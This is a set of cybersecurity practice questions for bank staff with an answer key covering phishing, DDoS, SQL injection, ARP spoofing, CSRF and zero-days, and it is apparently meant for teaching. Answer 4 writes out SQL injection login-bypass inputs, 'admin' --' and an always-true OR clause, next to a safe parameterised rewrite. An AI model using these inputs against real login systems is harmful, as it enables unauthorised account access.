## Practice (scenario questions)

1. A bank's IT team notices that a branch PC is sending large amounts of data to an unknown foreign IP at 2 am every night, although no one is using it. What could it be, and what should the team do?
2. An officer receives an email that appears to come from the Managing Director: "Transfer Tk 50 lakh to this vendor today, I am in a meeting, do not call." Name the attack and give four controls that would stop the payment.
3. Differentiate DoS and DDoS in a table of at least five rows, and say which controls a bank should use against a DDoS on its internet-banking site.
4. A login form sends this query: `SELECT * FROM staff WHERE id = '` + id + `' AND pin = '` + pin + `'`. Show an input that logs in without knowing the PIN, and rewrite the code safely.
5. Explain how an attacker on the same office Wi-Fi can read an employee's traffic using ARP spoofing. How do HTTPS and switch settings protect against it?
6. A customer says money was transferred from his account while he was logged in and browsing a "lottery" site in another tab. He never entered an OTP. What attack is this and how should the bank fix its application?
7. Why can an up-to-date antivirus fail to stop a zero-day attack? What can a bank still do?
8. Fill in: which CIA goal does each attack mainly hit? (a) ransomware, (b) SQL injection that reads customer data, (c) DDoS, (d) MITM that changes the amount in a transfer.

<details>
<summary>Answers</summary>

1. Likely **malware** turning the PC into a **bot** or spyware/data exfiltration (a trojan with a back door). Steps: isolate the PC from the network; block the foreign IP at the firewall; check other PCs for the same traffic; preserve logs and a disk image; identify and remove the malware (rebuild from a clean image); reset the passwords used on that PC; find the entry point (email, USB, unpatched software) and fix it; review DLP/SIEM alerts for what data left.

2. **Whaling / CEO fraud** (a spear-phishing attack on finance staff, often with **email spoofing**). Controls: **maker-checker** (a second officer must approve); call-back verification on a known number for any new payee or urgent request; SPF/DKIM/DMARC and mail filtering to flag spoofed or look-alike senders; payment limits and a rule that no payment skips normal approval; staff awareness that urgency plus secrecy is a red flag.

3. Table as in section 4 (sources, size, blocking, tracing, defence). Controls: DDoS protection/scrubbing service or CDN, rate limiting and IPS rules, load balancing and spare capacity, ISP upstream filtering, keeping core banking on a separate network.

4. Input id = `admin' --` (any PIN): the query becomes `... WHERE id = 'admin' --' AND pin = '...'`, so the PIN check is commented out. Or pin = `' OR '1'='1`. Safe version:
```java
PreparedStatement ps = con.prepareStatement(
    "SELECT * FROM staff WHERE id = ? AND pin_hash = ?");
ps.setString(1, id);
ps.setString(2, hash(pin));
```
plus input validation (id format) and a least-privilege DB account.

5. The attacker sends fake ARP replies saying "the gateway's IP is at my MAC". The employee's PC updates its ARP table and sends all Internet-bound traffic to the attacker, who forwards it on (so nothing seems wrong) while reading it. **HTTPS** encrypts the content, so the attacker sees only encrypted data, and a fake certificate would trigger a browser warning (**HSTS** stops a downgrade to HTTP). **Switch settings:** dynamic ARP inspection drops forged ARP replies; port security limits MAC addresses per port; client isolation on Wi-Fi stops guests talking to each other.

6. **CSRF.** Fix: CSRF tokens in every state-changing form; SameSite cookies; require OTP or re-authentication for fund transfers; check the Origin/Referer header.

7. Antivirus mostly matches **known signatures**; a zero-day exploit has no signature yet. The bank can still use behaviour-based EDR and SIEM anomaly alerts, IPS/WAF virtual patching, segmentation and least privilege to limit the damage, reduce exposed services, apply vendor fixes quickly, and keep tested backups and an incident-response plan.

8. (a) **Availability** (and confidentiality if data is also stolen); (b) **confidentiality**; (c) **availability**; (d) **integrity**.

</details>
